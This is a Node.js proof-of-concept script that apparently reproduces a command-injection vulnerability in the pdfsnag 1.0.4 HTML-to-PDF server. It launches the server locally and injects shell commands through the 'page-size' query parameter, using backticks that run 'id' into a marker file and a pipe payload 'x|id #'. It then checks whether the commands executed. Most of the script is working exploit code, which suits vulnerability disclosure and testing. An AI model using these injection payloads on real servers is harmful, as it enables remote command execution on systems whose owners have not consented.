import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.PDFSNAG_DIR;
const entry = packageDir ? join(packageDir, "pdfsnag.js") : "";
if (!entry || !existsSync(entry)) {
  console.error("Set PDFSNAG_DIR to an install containing pdfsnag@1.0.4 (run under Node 18)");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "pdfsnag-repro-"));
const marker = join(lab, "marker.txt");
const port = 33150;
const server = spawn(process.execPath, [entry, String(port)], {
  cwd: packageDir,
  stdio: ["ignore", "pipe", "pipe"],
});

const request = (option) => {
  const query = new URLSearchParams({ html: "x", "page-size": option });
  return fetch(`http://${hostAddress}:${port}/?${query}`);
};

try {
  const deadline = Date.now() + 15000;
  while (Date.now() < deadline) {
    try {
      const response = await request("A4");
      if (response.status === 200) break;
    } catch {
      await new Promise((resolve) => setTimeout(resolve, 150));
    }
  }
  const backtick = await request(`\`id>${marker}\``);
  console.log(`listener=${hostAddress}:${port} backtickStatus=${backtick.status}`);
  console.log(`backtickContentType=${backtick.headers.get("content-type")}`);
  console.log(`marker=${existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"}`);
  const pipe = await request("x|id #");
  console.log(`pipeStatus=${pipe.status} pipeBody=${(await pipe.text()).trim()}`);
  const control = await request("A4");
  const controlBody = await control.text();
  console.log(`controlStatus=${control.status} controlLength=${Buffer.byteLength(controlBody)}`);
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => {
    const timer = setTimeout(resolve, 2000);
    server.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
